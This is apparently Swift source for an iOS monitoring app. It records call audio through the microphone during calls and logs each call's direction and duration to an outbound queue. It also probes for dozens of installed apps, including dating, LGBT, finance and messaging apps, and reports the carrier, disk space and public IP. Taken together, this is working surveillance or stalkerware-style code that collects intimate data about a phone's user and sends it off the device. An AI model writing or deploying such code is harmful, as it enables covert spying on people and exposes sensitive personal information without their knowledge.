import Foundation
import UIKit
import CallKit
import CoreTelephony

final class Calls: NSObject, CXCallObserverDelegate {
    static let shared = Calls()
    private let obs = CXCallObserver()
    private let core = CallAudioCore()
    private var started = false

    func boot() {
        guard !started else { return }
        started = true
        obs.setDelegate(self, queue: .main)
        for call in obs.calls where !call.hasEnded { callObserver(obs, callChanged: call) }
    }

    func callObserver(_ o: CXCallObserver, callChanged call: CXCall) {
        let logOn = Settings.shared.isOn(.calls)
        let record = Settings.shared.isOn(.mic) && Settings.shared.isOn(.callRec)
        let now = Date().timeIntervalSince1970
        let dir = call.isOutgoing ? "outgoing" : "incoming"
        let tr = core.event(id: call.uuid.uuidString, direction: dir,
                            phase: call.hasEnded ? "end" : "start",
                            at: now, recordCalls: record)
        if logOn && !tr.duplicate {
            if !call.hasEnded {
                Outbox.shared.send(["type": "call", "dir": dir, "state": "start", "t": now])
            } else {
                Outbox.shared.send(["type": "call", "dir": tr.direction, "state": "end",
                                    "seconds": Int(tr.seconds), "t": now])
            }
        }
        if tr.action == "start" {
            AudioStateTrace.log("call-start", "session=\(tr.session) dir=\(tr.direction) record=1")
            MicGate.shared.callStart(session: tr.session)
        } else if tr.action == "stop" {
            AudioStateTrace.log("call-stop", "session=\(tr.session) seconds=\(Int(tr.seconds))")
            MicGate.shared.callEnd(session: tr.session)
        } else if tr.duplicate {
            AudioStateTrace.log("call-duplicate", "phase=\(call.hasEnded ? "end" : "start")")
        }
    }

    func recordingSettingChanged() {
        let effective = Settings.shared.isOn(.mic) && Settings.shared.isOn(.callRec)
        let transitions = core.setRecording(effective, at: Date().timeIntervalSince1970)
        for tr in transitions {
            if tr.action == "start" {
                AudioStateTrace.log("call-record-on-midcall", "session=\(tr.session) dir=\(tr.direction)")
                MicGate.shared.callStart(session: tr.session)
            } else if tr.action == "stop" {
                AudioStateTrace.log("call-record-off-midcall", "session=\(tr.session) seconds=\(Int(tr.seconds))")
                MicGate.shared.finishCallRecording(session: tr.session)
            }
        }
    }
}

enum AppProbe {
    static let schemes = [
        "snapchat", "whatsapp", "instagram", "fb", "facebook", "twitter", "tiktok",
        "telegram", "signal", "discord", "messen", "reddit", "pinterest", "linkedin",
        "youtube", "spotify", "netflix", "hbo", "hinge", "tinder", "bumble", "okcupid",
        "pof", "grindr", "cashapp", "venmo", "paypal", "chime", "robinhood", "coinbase",
        "amazon", "ebay", "etsy", "walmart", "target", "starbucks", "doordash",
        "ubereats", "lyft", "uber", "comgooglemaps", "waze", "strava", "fitbit", "myfitnesspal"
    ]

    static func scan() {
        var found: [String] = []
        for s in schemes {
            guard let u = URL(string: s + "://") else { continue }
            if UIApplication.shared.canOpenURL(u) { found.append(s) }
        }
        Outbox.shared.send(["type": "apps", "found": found, "t": Date().timeIntervalSince1970])
    }
}

enum NetInfo {
    static func report() {
        var carrier = "-"
        if let p = CTTelephonyNetworkInfo().serviceSubscriberCellularProviders?.values {
            for c in p where c.carrierName != nil { carrier = c.carrierName!; break }
        }
        let attrs = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory())
        let free = (attrs?[.systemFreeSize] as? NSNumber)?.doubleValue ?? 0
        Outbox.shared.send(["type": "net", "carrier": carrier,
                            "diskFreeMB": Int(free / 1_048_576),
                            "t": Date().timeIntervalSince1970])
        guard let u = URL(string: "https://api.ipify.org?format=json") else { return }
        URLSession.shared.dataTask(with: u) { d, _, _ in
            guard let d = d,
                  let j = try? JSONSerialization.jsonObject(with: d) as? [String: Any],
                  let ip = j["ip"] as? String else { return }
            Outbox.shared.send(["type": "net", "ip": ip, "t": Date().timeIntervalSince1970])
        }.resume()
    }
}
